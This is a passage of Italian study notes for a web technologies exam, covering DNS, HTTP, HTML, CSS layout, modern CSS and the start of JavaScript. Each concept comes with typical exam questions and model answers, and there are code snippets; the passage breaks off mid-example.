# Appunti Compatti Esame

Riscrittura ultra-densa di Lezione 1–33 per l'esame scritto. Ogni concetto dai file delle domande (o prerequisito diretto) ha il blocco `Domanda tipica:` con lo schema di risposta; i concetti solo-appunti sono compressi ma completi.


## Lezione 1 — DNS: Domain Name System

-**DNS** → sistema distribuito gerarchico: nomi host ↔ indirizzi IP, delega per zona, cache diffuse. → Non è né server singolo né DB centrale.

Domanda tipica: "Cos'è il DNS e perché non è un singolo server?" — Sistema distribuito e gerarchico che traduce nomi host↔IP con delega per zona; non è un server único né un DB centrale perché scala e autonomia impongono delega + cache nel resolver.
-**Nome di dominio** → etichette da dx a sx: `host.terzo.secondo.primo`, ogni etichetta ≤63 caratteri, nome completo ≤255; label "root" vuota. → FQDN = nome completo con root. → Caso limite: un solo punto finale esplicito la root.

Domanda tipica: "Com'è strutturato un nome di dominio?" — Etichette lette da dx a sx (host.terzo.secondo.primo), ognuna ≤63 caratteri, nome completo ≤255, label root vuota; FQDN = nome completo fino alla root.
-**Dominio vs zona** → dominio = albero logico completo; zona = porzione con delega (non autorevolmente gestita dal server che la contiene). → Un dominio può dividersi in più zone; ogni zona ha un primary NS autorevole. → Caso limite: sottoalbero delegato = zona a sé stante.

Domanda tipica: "Differenza tra dominio e zona?" — Dominio = albero logico completo; zona = porzione con delega, gestita autorevolmente da un server; un dominio si spezza in più zone, ogni zona ha un primary NS.
-**Root server** → 13 identità logiche (anycast, centinaia di istanze); rispondono solo per la root, rinviano ai TLD.
-**TLD server** → gestiscono estensioni (.com, .it, .org…) e new gTLD; per ogni nome nella zona indicano i NS autorevoli.
-**Authoritative NS** → server che detiene la vera mapta nome→IP della zona; risponde solo a query per la propria zona.
-**Local DNS server (resolver)** → acting per un client; è l'unico punto di cache; gestisce recursor. → Recursor = processo/istanza del resolver.

Domanda tipica: "Qual è il ruolo del local DNS server?" — Acting per il client, è l'unico punto di cache; il recursor fa da delegatore tra client e server autorevolifollowing le deleghe fino alla risposta.
-**Query ricorsiva vs iterativa** → ricorsiva: client→resolver, il resolver fa da delegatore fino in fondo; iterativa: il resolver riceve riferimenti (NS + glue) e li segue da solo. → Caso limite: glue record quando il NS indicato è dentro la zona stessa (evita ciclo di delega).

Domanda tipica: "Differenza tra query ricorsiva e iterativa?" — Ricorsiva: client→resolver, il resolver delega fino in fondo; iterativa: il resolver riceve riferimenti (NS+glue) e li segue da solo; glue quando il NS è dentro la zona.
-**Tipi di risposta** → NXDOMAIN (nome inesistente), NODATA/NOERROR senza record (nome esiste ma quel tipo manca), NOERROR con record. → Differenza chiave: NXDOMAIN = nome assente; NODATA = nome presente, tipo assente.

Domanda tipica: "NXDOMAIN o NODATA?" — NXDOMAIN = nome inesistente nell'albero; NODATA (NOERROR senza answer) = nome presente ma quel tipo manca; NOERROR con record = risposta positiva.

>` ```bash
>` ;; ->>HEADER<<- opcode: QUERY, status: NXDOMAIN
>` ;webtechnologies.unina.it.        IN      A
>` ```

>` ```bash
>` $ dig www.docenti.unina.it A     → NOERROR, A 143.225.212.48
>` $ dig docenti.unina.it A         → NOERROR, nessuna ANSWER SECTION
>` ```
-**RR types** → A (IPv4), AAAA (IPv6), CNAME (alias → altro nome, non IP), NS (delega zona), MX, TXT, PTR, SOA. → AAAA = equivalente IPv6 di A. → CNAME non può coesistere con altri tipi sullo stesso nome (tranne DNSSEC).
-**Cache e TTL** → ogni RR porta TTL; resolver e client memorizzano fino a scadenza; cold cache = catena completa di query.
-**dig** → tool di test DNS: `dig nome`, `dig +trace` (deleghe), `dig @server tipo nome`; mostra TTL, flags (aa = authoritative).

>` ```bash
>` $ dig @8.8.8.8 squids.unina.it. +trace
>` ```

>` ```bash
>` .                    87203   IN      NS      h.root-servers.net.
>` it.                  172800  IN      NS      m.dns.it.
>` unina.it.            3600    IN      NS      dscna2.unina.it.
>` squids.unina.it.     1800    IN      A       143.225.131.206
>` ```

Domanda tipica (NXDOMAIN vs NODATA; ricorsiva/iterativa): "NXDOMAIN significa che il nome non esiste nell'albero DNS; NODATA (NOERROR senza answer) significa che il nome esiste ma non ha record di quel tipo. La query dal client al resolver è ricorsiva; dal resolver ai server gerarchici è iterativa: ogni server risponde o con il record o con una delega (NS + glue se dentro zona), fino all'autorevole."

## Lezione 2 — HTTP: The Hypertext Transfer Protocol

-**HTTP** → protocollo request/response stateless su TCP; definisce sintassi messaggi e semantica. → Lo stato non è mantenuto dal protocollo: ogni request è autonoma.

Domanda tipica: "HTTP è stateless: cosa significa?" — Ogni request è autonoma, il protocollo non conserva stato tra richieste; lo stato applicativo va gestito fuori (sessioni, token, idempotenza dei metodi).
-**URL** → schema://host:porta/percorso?query#frammento; porta default 80 (HTTP) / 443 (HTTPS); frammento non inviato al server. → Caso limite: URL relativo risolto contro base URL.

Domanda tipica: "Componenti di un URL e porte di default?" — schema://host:porta/percorso?query#frammento; porte default 80 (HTTP)/443 (HTTPS); il frammento non è inviato al server; URL relativo risolto contro la base.
-**Header Host** → obbligatorio dal 1.1; porta il dominio richiesto; permette virtual hosting (più siti su stesso IP/porta). → Senza Host il server deve rispondere 400.

Domanda tipica: "Perché l'header Host è obbligatorio?" — Dal 1.1 porta il dominio richiesto e abilita il virtual hosting (più siti su stesso IP/porta); senza Host il server deve rispondere 400.
-**Server statici** → HTTP come protocollo di trasferimento di risorse; il web è formato da risorse identificate da URL.
-**File /etc/hosts** → mapping statico nome→IP locale, precedenza sulla risoluzione esterna; usato per debug/sperimenti.
-**Metodi e sicurezza/idempotenza** → safe (GET, HEAD, OPTIONS: nessun effetto collaterale); idempotente (riapplicato più volte = stesso stato: GET, HEAD, PUT, DELETE, OPTIONS; NON POST). → Caso limite: PUT identico più volte = stesso risultato; POST no.

Domanda tipica: "Quali metodi sono safe e idempotenti?" — Safe (nessun effetto collaterale): GET, HEAD, OPTIONS; idempotenti (n volte = stesso stato): GET, HEAD, PUT, DELETE, OPTIONS; POST no → per evitare duplicati usare PUT/DELETE.
-**Status codes** → 1xx info, 2xx ok (200, 201, 204), 3xx redirection (301, 302, 304, 307), 4xx client error (400, 401, 403, 404, 405), 5xx server error (500, 502, 503). → 3xx: 301 permanente, 302 temporanea, 304 Not Modified (cache), 307 temporanea con stesso metodo.
-**Messaggi** → request line + header + body vuoto opzionale; response = status line + header + body.

>` ```http
>` HTTP/1.1 200 OK
>` Content-Type: text/plain
>` Content-Length: 153
>` ```

Domanda tipica (idempotenza/safe): "Un metodo è safe se non modifica lo stato sul server (GET, HEAD, OPTIONS); idempotente se n volte la stessa request produce lo stesso stato (PUT, DELETE sì; POST no). Perché conti/azioni non duplicate si usano PUT/DELETE o chiavi idempotenti, mai POST ripetuto."

## Lezione 3 — HTTP Rappresentazioni, Efficienza e Sicurezza

-**Content negotiation** → server sceglie rappresentazione tra quelle disponibili secondo header client: Accept, Accept-Language, Accept-Encoding, Accept-Charset. → Header di risposta: Vary elenca gli header considerati (senza Vary la cache può servire la versione sbagliata).

Domanda tipica: "Come funziona la content negotiation?" — Il client dichiara Accept, Accept-Language, Accept-Encoding, Accept-Charset; il server sceglie tra le rappresentazioni disponibili; Vary elenca gli header considerati, senza Vary la cache può servire la versione sbagliata.

>` ```http
>` GET /sections/wisdom.txt HTTP/1.1
>` Host: book-of-programming.local
>` Accept: text/plain
>` Accept-Language: en, it;q=0.9, fr;q=0.8
>` Accept-Encoding: gzip, deflate, br
>` Accept-Charset: utf-8, iso-8859-1;q=0.7, *;q=0.7
>` ```

>` ```http
>` HTTP/1.1 200 OK
>` Content-Type: text/plain
>` Content-Language: it
>` Content-Encoding: br
>` Content-Charset: utf-8
>` 
>` Contenuto in italiano.
>` ```
-**Cache-Control** → direttive: max-age (freschezza in secondi), s-maxage (cache condivise), no-cache (ricontrollare sempre, anche da cache), no-store (mai salvare), must-revalidate, public/private, immutable. → no-cache ≠ no-store: no-cache permite memorizzazione ma forza revalidazione.

Domanda tipica: "Differenza tra no-cache e no-store?" — no-cache: memorizza ma forza la revalidazione a ogni uso; no-store: vieta ogni memorizzazione; max-age fissa la freschezza in secondi, s-maxage vale per le cache condivise.

```http
HTTP/1.1 200 OK
Date: Thu, 13 Aug 2026 08:00:00 GMT
Cache-Control: public, max-age=300 
```
-**Validatori** → Last-Modified/If-Modified-Since (data), ETag/If-None-Match (identificatore forte/debole). → Risposta 304 Not Modified senza body; client riusa cache. → ETag vince su Last-Modified quando disponibile.

```http
ETag: "article-v7"  
Last-Modified: Thu, 13 Aug 2026 08:15:00 GMT 
```
-**HTTPS/TLS** → HTTP su TLS: confidentialità (crittografia), integrità (MAC), autenticazione (certificato X.509, CA). → Handshake: negoziazione cipher, verifica certificato, chiave di sessione. → Caso limite: downgrading/attacchi MITM se certificato non verificato.

Domanda tipica: "Quali proprietà garantisce HTTPS?" — Confidentialità (crittografia), integrità (MAC), autenticazione (certificato X.509 verificato su CA); handshake: negoziazione cipher, verifica certificato, chiave di sessione; senza verifica del certificato si apre il MITM.
-**Head-of-Line blocking** → in HTTP/1.1 una risposta bloccata blocca la pipeline; HTTP/2 risolve a livello frame/multipli stream ma resta HoL a livello TCP. → HTTP/3/QUIC su UDP elimina HoL TCP: ogni stream è indipendente.

Domanda tipica: "Cos'è la HoL blocking e come la risolve HTTP/3?" — In HTTP/1.1 una risposta bloccata blocca la pipeline; HTTP/2 la sposta a livello TCP (frame multiplex ma ordine TCP unico); HTTP/3/QUIC su UDP dà stream indipendenti, zero HoL.
-**HTTP/2** → binario, multiplexing, header compression (HPACK), server push; non cambia semantica.
-**HTTP/3** → QUIC/UDP, connessione 0-RTT, TLS integrato, stream indipendenti.

Domanda tipica (caching/validatori): "La cache usa Cache-Control: max-age per la freschezza; se scaduto revalida con If-None-Match (ETag) o If-Modified-Since; il server risponde 304 se la risorsa è identica, il client riusa la copia locale. no-cache forza la revalidazione, no-store vieta la memorizzazione."

## Lezione 4 — HTML: Hypertext Markup Language

-**Struttura documento** → `<!DOCTYPE html>`, `<html>`, `<head>` (meta, title, link), `<body>`; titolo in `<title>`.

Domanda tipica: "Componenti minimi di un documento HTML?" — `< !DOCTYPE html>`  `< html>`  `< head>` (meta, title, link), `< body>`  il titolo del documento sta in `< title>`  non in un heading.
-**Elementi e attributi** → sintassi `<tag attr="val">contenuto</tag>`; elementi vuoti (br, img, input) senza closing; attributi booleani (disabled) presenti = true. → Caso limite: attributi duplicati → primo vince.

Domanda tipica: "Sintassi di un elemento e casi limite?" — `< tag attr="val">contenuto</tag>`  elementi vuoti (br, img, input) senza closing; attributi booleani (disabled) presenti = true; attributi duplicati → vince il primo.

>` ```html
>` `< tagName attr1="value" attr2>` ... `< \tagName>
>` ```
-**Link/URL** → `<a href>`; href relativo risolto contro documento base; `#frammento`, `mailto:`, target.

Domanda tipica: "Come si risolve un href relativo?" — Contro l'URL base del documento; supporta #frammento (scroll, non inviato), mailto:, target per la finestra di destinazione.
-**Tabelle** → table, tr, th/td, thead/tbody/tfoot, colspan/rowspan, caption; header con scope.
-**Liste** → ul/ol/li, dl/dt/dd; annidamento.
-**Entità** → `&amp;` `&lt;` `&gt;` `&quot;` `&nbsp;`; usate per caratteri reserved.
-**img/alt** → `<img src alt>`; alt = testo alternativo obbligatorio per accessibilità/SEO; srcset/picture per risoluzione multiple (art direction `<picture><source media>`).

Domanda tipica: "A cosa serve l'attributo alt?" — Testo alternativo obbligatorio per accessibilità (screen reader) e SEO quando l'immagine non è visibile; srcset/picture danno più risoluzioni, `< source media>` per art direction.
-**Form e submission** → `<form method action>`; GET (dati in URL, bookmarkizzabile, limite lunghezza) vs POST (nel body); method enctype.

Domanda tipica: "GET o POST per la submission?" — GET mette i dati nell'URL (bookmarkizzabile, limite di lunghezza, idempotente); POST nel body (nessun limite, per dati che modificano stato); method e enctype definiscono la codifica.

```html
<form action="/handler.html" method="GET">
Message: `< input type="text" name="msg"><br>
Number: `< input type="number" name="num"><br>
<input type="submit">
</form>
```
-**Successful controls** → solo i controllanti "successful" sono inviati: non lo sono disabled, input non visibili, radio/checkbox non selezionati, submit non attivato. → nome mancante = non inviato.
-**URL encoding** → spazi → `%20` o `+`; caratteri reserved percent-encoded; encodeURIComponent per dati utente.

Domanda tipica: "Come si codificano i dati in un URL?" — Spazi → %20 o +, caratteri reserved percent-encoded; encodeURIComponent per dati utente; senza encoding i caratteri reserved si interpretano come sintassi.
-**Validazione** → required, pattern, type=email/number, min/max; client-side + server-side obbligatoria.
-**Tag semantici** → header, nav, main, article, section, aside, footer, figure; strutturano il significato, non solo l'aspetto.

Domanda tipica: "Perché usare i tag semantici?" — header, nav, main, article, section, aside, footer descrivono il significato della struttura, non solo l'aspetto; migliorano accessibilità, SEO e leggibilità del documento.
-**Tag soup** → markup malformato/non chiuso; il parser HTML corregge (error recovery), ma lo standard exige bilanciamento; tool di lint per verificarlo.

Domanda tipica: "Cos'è il tag soup?" — Markup malformato o non chiuso; il parser HTML ha error recovery e corregge, ma lo standard exige bilanciamento e legittimità; si verifica con lint/validator.

Domanda tipica (successful controls): "In una submission solo i controllanti successful contribuiscono: un campo è successful se è enabled, non hidden, ha nome, ed è selezionato se radio/checkbox. disabled, campi senza name e select non selezionati non arrivano al server."

## Lezione 5 — CSS: Cascading Style Sheets

-**Ruolo CSS** → separa presentazione da struttura; applica regole agli elementi via selettori; tre livelli: user agent styles, author, user.

```css
selector {
    property: value;
    property: value;
}
```
-**Inclusione** → `<link rel=stylesheet>`, `<style>` interno, attributo `style` (inline). → Stile inline vince su regole esterne non-important.

Domanda tipica: "Come si include CSS in una pagina?" — Tre modi: `< link rel=stylesheet>` esterno, `< style>` interno, attributo style inline; lo stile inline vince su regole esterne non-important.

```html
<em style="color: fuchsia; font-weight: bold;">inline style</em>
```
-**Selettori semplici** → tipo (`p`), classe (`.c`), id (`#i`), universal (`*`), gruppo con virgola. → Composti: `.a.b#c` = intersezione.

Domanda tipica: "Cosa seleziona .a.b#c?" — Intersezione: elementi con entrambe le classi e quell'id; il gruppo con virgola è unione di selettori; * seleziona tutto ma non conta per la specificità.

```css
[for] { background: yellow; }        /* tutti gli elementi con attributo for */
[type='number'] { background: cyan; } /* tutti gli elementi con type=number */
```

```css
[href^='https'] { color: red; }  /* inizia con https */
[href$='.it/']  { color: green; } /* termina con .it/ */
```
-**Combinatori** → discendente (spazio), figlio (`>`), fratello adiacente (`+`), fratelli generali (`~`).

Domanda tipica: "Differenza tra combinatore e figlio?" — Spazio = discendente a qualunque profondità; >` = figlio diretto; + = fratello adiacente; ~ = fratelli generali successivi.

```css
section em { color: teal; }        /* discendente */
main >` em  { color: teal; }         /* figlio diretto */
.master + li { color: red; }        /* fratello adiacente */
.master ~ li.disciple { color: red; } /* fratelli successivi */
```
-**Pseudo-classi/pseudo-elementi** → :hover, :focus, :nth-child(n), :not(), :has(), :first-child; ::before, ::after, ::first-line. → :has() = selettor relativo (padre condizionale sui discendenti); :not() non conta per la specificità del proprio argomento ma sì per l'argomento interno.

Domanda tipica: "Cosa fanno :has() e :not()?" — :has() è il selettor relativo: un elemento vince se ha un discendente che soddisfa l'argomento; :not() esclude gli elementi che matchano, la specificità tiene conto dell'argomento interno.

```css
em:last-of-type { color: red; }
li:nth-child(even) { color: red; }
li:nth-child(odd)  { color: blue; }
```

```css
p::first-letter { font-weight: bold; }
.narrator::before {
    content: "Narrator >>` ";
    font-weight: bold;
}
```
-**Cascata** → conflitto risolto per: origine, specificità, ordine (ultimo vince), !important sopra tutto (per origine). → !important in CSS autore vince su stile inline non-important.

Domanda tipica: "Come si risolve un conflitto in cascata?" — Ordine: !important, poi specificità (terna A,B.C), poi ordine di apparizione (ultima vince); a parità di tutto vale l'ultima regola; le proprietà ereditate non prendono parte alla cascata.

```mermaid
flowchart LR
  A["Proprietà in conflitto"] -->` B1{Stesso bucket origine/importanza?}
  B1 -- "No" -->` B1w["Vince il bucket più specifico"]
  B1 -- "Sì" -->` B2{Stesso layer?}
  B2 -- "No" -->` B2w["Vince il layer più specifico"]
  B2 -- "Sì" -->` B3{Stessa specificità?}
  B3 -- "No" -->` B3w["Vince il selettore più specifico"]
  B3 -- "Sì" -->` B4["Vince l'ultima regola apparsa"]
```

```css
h1 { color: red !important; }
```

```css
h1 { color: red; }
h1 { color: blue; } /* vince blue */
```
-**Specificità** → terna (A,B,C): A=#id, B=.classe/[attr]/:pseudo-class, C=tipo/::pseudo-element; * non conta. → `:is()` = max specificità tra argomenti; `:where()` = (0,0,0).
-**Ereditarietà** → alcune proprietà (color, font) si ereditano; altre no (border, margin); `inherit` forza l'ereditarietà.

```css
p {
    font-family: sans-serif;
    color: red;
}
/* l'elemento `< em>` dentro `< p>` eredita color e font-family */
```
-**em/rem** → em = font-size dell'elemento (o del contesto per padding/margin); rem = font-size root (html); rem più stabile per layout coerente.

Domanda tipica (cascata/specificità): "Il conflitto si risolve: prima !important, poi specificità (terna A,B,C: id >` classe/pseudo-classe/attr >` tipo), poi ordine di apparizione; a parità tutto vale l'ultima regola. :is() prende la max specificità degli argomenti, :where() è sempre zero."

## Lezione 6 — CSS: Layouts, Responsive Design

-**Unità** → absolute (px, cm), relative (em, rem, %, vw/vh, ch); clamp(min, pref, max) per valori fluidi limitati. → em vs rem: rem indipendentemente dal contesto.

Domanda tipica: "em o rem per dimensionare?" — rem è relativo al font-size root (html), indipendente dal contesto; em dipende dal font-size dell'elemento (o del contesto per margin/padding); per layout coerente si preferisce rem.

```css
div {
    width: 2.54cm;  /* centimetri */
    height: 1in;    /* pollici */
    border: 2mm solid black; /* millimetri */
    font-size: 24px; /* pixel */
}
```

```css
.b { width: 50%; height: 50%; } /* 50% del padre */
```

```css
p { font-size: 1.5rem; }
span { font-size: 1.5em; }
```

```css
div { height: 50vh; }
.b { width: 50vw; font-size: 10vw; }
```
-**Box model** → content, padding, border, margin; `box-sizing: border-box` include padding/border nella width; margin collapse verticale tra fratelli.

Domanda tipica: "Componenti del box model ed effect di border-box?" — content, padding, border, margin; box-sizing: border-box include padding/border nella width; i margin verticali tra fratelli adiacenti collassano nel maggiore.

>` ```mermaid
>` flowchart LR
>`     subgraph margin["Margin (spazio attorno)"]
>`         subgraph border["Border (confine)"]
>`             subgraph padding["Padding (spaziatura interna)"]
>`                 content["Content box (figli dell'elemento)"]
>`             end
>`         end
>`     end
>` ```
-**Flow/layout normale** → block in colonna, inline in riga; display: block/inline/inline-block/none.

```css
em { display: inline-block; width: 50px; height: 50px; }
```
-**Float** → elemento fluttuante a sinistra/destra, il testo lo circonda; clearfix per contenere i figli; spesso sostituito da flex.

Domanda tipica: "Cosa fa float e perché il clearfix?" — L'elemento fluttuante a sinistra/destra e il testo lo circonda; i figli fluttuanti escono dal flusso del contenitore, il clearfix (clear) li rimette dentro.

```css
img { float: left; margin-right: 1rem; }
p+p { clear: both; }
```
-**Position** → static, relative (spostamento dal flusso), absolute (via da flusso, relativa a un ancestor positioned), fixed (viewport), sticky (relative fino a soglia poi fixed). → sticky richiede top/bottom e un ancestor con overflow visibile.

Domanda tipica: "Valori di position e comportamento?" — static (flusso), relative (spostamento dal flusso, occupa comunque il posto), absolute (via dal flusso, relativa all'ancestor positioned), fixed (rispetto al viewport), sticky (relative fino a soglia top/bottom, poi fixed).

```mermaid
flowchart TD
    static["static<br/>normal flow"] -->` relative["relative<br/>rispetto alla posizione normale"]
    static -->` absolute["absolute<br/>rispetto all'antenato posizionato"]
    static -->` fixed["fixed<br />rispetto al viewport"]
    static -->` sticky["sticky<br/>relative → fixed a soglia"]
```

```css
nav { position: sticky; top: 0px; }
a  { position: fixed; bottom: 2rem; right: 2rem; }
```
-**Flexbox** → container flex, asse principale/trasversale; justify-content (principale), align-items (trasversale), flex-direction, wrap, gap; flex-grow/shrink/basis sugli item. → flex: 1 = grow 1, shrink 1, basis 0.

```mermaid
flowchart LR
    subgraph container["flex container"]
        direction LR
        item1["flex item"] --- item2["flex item"] --- item3["flex item"]
    end
    main["main axis (flex-direction: row)"] -.- container
    cross["cross axis (ortogonale)"] -.- container
```

```css
.container {
    display: flex;
    justify-content: space-around;
    align-items: center;
}
```
-**Grid** → grid-template-columns/rows, grid-area, span; layout bidimensionale.

```css
.container {
    display: grid;
    grid-template-columns: 1fr 100px;
    grid-template-rows: 20px 50px 100px;
    gap: 10px;
}
```

```css
body {
    display: grid;
    grid-template-columns: 70vw 1fr;
    grid-template-areas:
      "header header"
      "navbar navbar"
      "main sidebar"
      "footer footer";
}
header { grid-area: header; }
aside  { grid-area: sidebar; }
```
-**Media queries** → `@media (max-width: 768px) { … }`; breakpoint per dispositivo; mobile-first = base per mobile, min-width per desktop.

Domanda tipica: "Sintassi e uso di una media query?" — @media (condizione) { regole }; es. max-width per breakpoint; mobile-first = regole base per mobile + min-width per desktop; media_type omesso = all.

```css
@media print {
    body { color: black; background: transparent; }
}
```

```css
@media screen and (orientation: landscape) { /* ... */ }
@media (min-width: 768px) { /* ... */ }
```
-**Responsive design** → layout fluido + immagini flessibili + media queries; viewport meta tag `<meta name="viewport" content="width=device-width, initial-scale=1">` necessario su mobile, altrimenti zoom out di default.

Domanda tipica: "A cosa serve il viewport meta tag?" — Senza, il mobile renderizza in un virtual viewport ~980px e scala la pagina giù; `< meta name=viewport content="width=device-width, initial-scale=1">` usa la larghezza reale del device; layout fluido + immagini flessibili + media queries.

```html
<meta name="viewport" content="width=device-width, initial-scale=1">
```

```css
@media (max-width: 800px) { main { width: 400px; } }
@media (min-width: 800px) { main { width: 500px; } }
```

```css
body { display: flex; flex-wrap: wrap; }
@media (min-width: 768px) { main { width: 70%; } aside { width: 20%; } }
img { width: 20%; min-width: 100px; }
```

```mermaid
timeline
    title Storia dei layout web
    1990s : Fixed-width (640px)
    2000s : Liquid layouts (percentuali)
    2006 : Siti separati mobile (UA sniffing)
    2009 : Adaptive layouts (media queries + fixed)
    2010 : Responsive design (media queries + liquid)
```

```mermaid
flowchart LR
    p["Pagina (larghezza qualunque)"] -->` v["Render nel virtual viewport (980px)"]
    v -->` s["Scale-down alla larghezza del device"]
```

Domanda tipica (flex/sticky): "Flexbox distribuisce su un asse: justify-content agisce sull'asse principale, align-items su quello trasversale; con flex-direction: column gli assi si invertono. sticky combina relative e fixed: l'elemento scorre finché non raggiunge top/bottom, poi si blocca; richiede un ancestor scrollabile e none dei valori auto."

## Lezione 7 — Modern and Adaptive CSS

- **Modern CSS = layer sopra CSS3** → evolve più lentamente di JS → feature supportate da tutti i browser moderni.
  - Domanda tipica: "Che cosa significa che il Modern CSS è un layer sopra CSS3 e perché evolve più lentamente di JavaScript?" Motivazione: le feature moderne (custom properties, :is(), container queries) sono standard retroattivi e browser-agnostic, non rompono il CSS esistente.
- **Cascade/Specificity (ripasso rapido, già L4)** → specifico batte classe batte elemento; `!important` vince su tutto; a pari specificità vince l'ultimo dichiarato; ereditarietà dai genitori. Prerequisito diretto delle domande su `:is()`/`:where()`.
  - Domanda tipica: "Assegna l'ordine di vittoria tra elemento, classe, selettore ID e !important; cosa vince a parità di specificità?" Motivazione: è la base per prevedere quale regola si applica a un elemento.
- **Pseudo-classi funzionali** → `:is(sel...)`, `:where(sel...)`, `:not(sel...)` accettano liste di selettori. `:is()` = specificità del selettore più specifico tra quelli passati; `:where()` = specificità 0; `:not()` = specificità del suo argomento.
```css
:is(header, main, footer) a em { color: red; }
button:is(:hover, :focus, :active) { color: red; }
```

```css
ol:has(.active) { background-color: lightgray; }
li:has(+ .selected) { color: red; }
```

  - Domanda tipica: "Confronta `:is()` e `:where()` in termini di specificità e di effetto su una regola con più selettori; quando conviene usare l'uno o l'altro?" Motivazione: `:where()` azzera la specificità → utile per stili di base facili da sovrascrivere; `:is()` mantiene la specificità del più forte → utile per raggruppare senza perdere forza in cascade.
- **Custom properties** → `--nome: valore` dichiarate in `:root` o in un selettore; letture con `var(--nome)`. Dinamiche: riassegnabili da JS, modificabili al hover/focus, cascaded.
  - Domanda tipica: "Che differenza c'è tra una custom property e una variabile di un preprocessor, e perché si dice dinamiche e cascaded?" Motivazione: le custom property vive nel DOM, è riassegnabile da JS e partecipa alla cascata/endità.
```css
:root {
  --primary-color: #663399;
}
h1 { color: var(--primary-color); }
```

```css
:root { --accent: #cfa2fb; }
button { background: var(--accent); }
.warning { --accent: orangered; }
```

- **`var()` con fallback** → `var(--x, 10px)` usa il fallback se la variabile non è definita.
```css
.notice { color: var(--notice-color, darkred); }
```

- **`@property`** → registra una custom property con `syntax`, `inherits`, `initial-value`; abilita transizioni/animazioni su di essa e tipi (es. `<angle>`).
  - Domanda tipica: "A cosa servono syntax, inherits e initial-value in @property e quale limite delle custom properties abbattono?" Motivazione: senza registrazione la property è una stringa opaca, non tipizzata né animabile.
```css
@property --accent {
  syntax: "<color>";
  inherits: false;
  initial-value: teal;
}
```

- **Funzioni matematiche CSS** → `calc()` (somme/resti tra unità), `min()`, `max()`, `clamp(min, val, max)`. `clamp()` è la base del fluid typography/spacing.
  - Domanda tipica: "Differenza tra clamp(min, val, max), min() e max(); scrivi un esempio di fluid typography con clamp()." Motivazione: clamp() è la base di tipografia/spaziature fluide senza media query.
```css
.item { width: calc(100% - 20px); margin: auto; }
```

- **Unità viewport dinamiche** → `svh`/`lvh`/`dvh`: small/large/dynamic viewport height; `dvh` reagisce alle barre del browser mobile.
- **Container queries** → `container-type: inline-size` su un genitore + `@container (condizione)` sui figli: lo stile dipende dalla dimensione del container, non della viewport. Rispetto alle media query: il contesto è il componente, non la finestra.
```css
aside { container-type: inline-size; }
@container (max-width: 300px) {
  .card { background-color: lightgreen; }
  .card :is(h2, p) { font-size: 1em; }
}
```

  - Domanda tipica: "Descrivi la sintassi di una container query e spiega perché risolve il limite delle media query per componenti riutilizzabili." Motivazione: un componente deve adattarsi allo spazio che il layout gli dà, non alla larghezza della finestra.
- **`gap` in flex/grid** → spaziatura tra elementi senza margin; `row-gap`/`column-gap`.
- **Shorthand `flex`** → `flex: grow shrink basis`; `flex: 1` = `1 1 0%`.
```css
.item { flex: 1 1 100px; }  /* equivale a flex-grow:1; flex-shrink:1; flex-basis:100px */
```

- **`@supports`** → applica stili solo se il browser supporta una coppia (property: valore); feature detection CSS.
```css
.cards { display: block; }
@supports (display: grid) {
  .cards { display: grid; grid-template-columns: 1fr 1fr; }
}
```

- **Nesting nativo con `&`** → `&` rappresent il selettore genitore; permette annidamento di regole e media query dentro le regole.
  - Domanda tipica: "Come funziona & nel nesting nativo e dentro quali costrutti si può annidare?" Motivazione: & rappresenta il selettore genitore; si possono annidare regole, media query e selettori.
```css
.card {
  background-color: lightblue;
  :is(h2, p) { font-size: 1.25em; }
}
```

```css
.card {
  background: white;
  &:hover { background: lavender; }
  & >` h2 { color: rebeccapurple; }
}
```

- **Immagini responsive** → `srcset` per offerte multiple per DPR/larghezza; `<picture>` con `<source media=...>` per arte direction; `sizes` per dichiarare la larghezza resa.
  - Domanda tipica: "Quando si usa srcset, quando `< picture>` e a cosa serve sizes?" Motivazione: srcset offre risoluzioni della stessa immagine per DPR/larghezza; `< picture>` cambia l'arte (arte direction); sizes dichiara la larghezza resa.
```html
<img src="fu-tzu-400.jpg"
     srcset="fu-tzu-400.jpg 400w, fu-tzu-800.jpg 800w, fu-tzu-1200.jpg 1200w"
     alt="Portrait of the great master Fu-Tzu">
```

```html
<picture>
  `< source media="(max-width: 200px)" srcset="fu-tzu-400.png">
  `< source media="(max-width: 400px)" srcset="fu-tzu-800.png">
  `< img src="fu-tzu-1200.png" alt="Portrait of the great master Fu-Tzu">
</picture>
```

- **Media query su preferenze utente** → `prefers-color-scheme`, `prefers-reduced-motion`, `prefers-contrast`, `forced-colors`: stili alternativi per preferenze di accessibilità/ambiente.
  - Domanda tipica: "Che cosa fanno prefers-color-scheme e prefers-reduced-motion e perché contano per l'accessibilità?" Motivazione: permettento di offrire temi/animazioni alternativi alle preferenze di sistema dell'utente.
```css
:root { --bg-color: white; --text-color: indigo; }
@media (prefers-color-scheme: dark) {
  :root { --bg-color: indigo; --text-color: white; }
}
```


## Lezione 8 — JavaScript
```html
<script>` console.log("Hello World!"); `< /script>
<script src="script.js"></script>
```


- **`var` vs `let` vs `const`** → `var` function-scoped e hoisted (valore `undefined` prima dell'assegnazione); `let`/`const` block-scoped, non inizializzate → TDZ (temporal dead zone) finché non esegue la dichiarazione. `const` = binding non riassegnabile (oggetti comunque mutabili).
```javascript
let bool;
bool = true;
if (bool) {
    let msg = "Hello"; // visibile solo dentro il blocco
    console.log(msg);
}
```

```javascript
{
    console.log(x); // ReferenceError: can't access 'x' before initialization
    let x = 1;
}
```

```javascript
if (true) {
    console.log(n); // undefined (non errore!)
    var n = 1;
}
console.log(n); // 1
```

  - Domanda tipica: "Spiega TDZ, hoisting e la differenza tra `var`, `let` e `const`; cosa succede se leggi una `let` prima della sua dichiarazione?" Motivazione: verifica comprensione dello scope e del ciclo di vita dei binding.
- **`this`** → dipende da COME la funzione è chiamata: metodo → oggetto; chiamata libera → `undefined` (strict) o `window`; `new` → nuova istanza; arrow function → `this` lessicale del contesto di definizione.
  - Domanda tipica: "Spiega come cambia il valore di this nei quattro modi di chiamata: metodo, chiamata libera, new, arrow function." Motivazione: this è determined dalla modali di chiamata, non da dove la funzione è scritta.
```javascript
let john = { name: "John", greet() { console.log(`Hi, I'm ${this.name}!`); } };
```

```javascript
function Pet(name, species) {
    this.name = name;
    this.species = species;
}
let rick = new Pet("Richard", "Lizard");
```

- **Arrow function** → senza proprio `this`/`arguments`/`new`; ideali per callback e metodi di oggetto che devono vedere il `this` esterno.
  - Domanda tipica: "Perché una arrow function non ha il proprio this/arguments e quando non conviene usarla?" Motivazione: eredita il this lessicale; non va usata come metodo di oggetto né come costruttore.
- **Closure** → funzione che ricorda l'ambiente lessicale in cui è creata; utile per stato privato, counter, factory.
```javascript
function getGreeter(message) {
    let sep = ",";
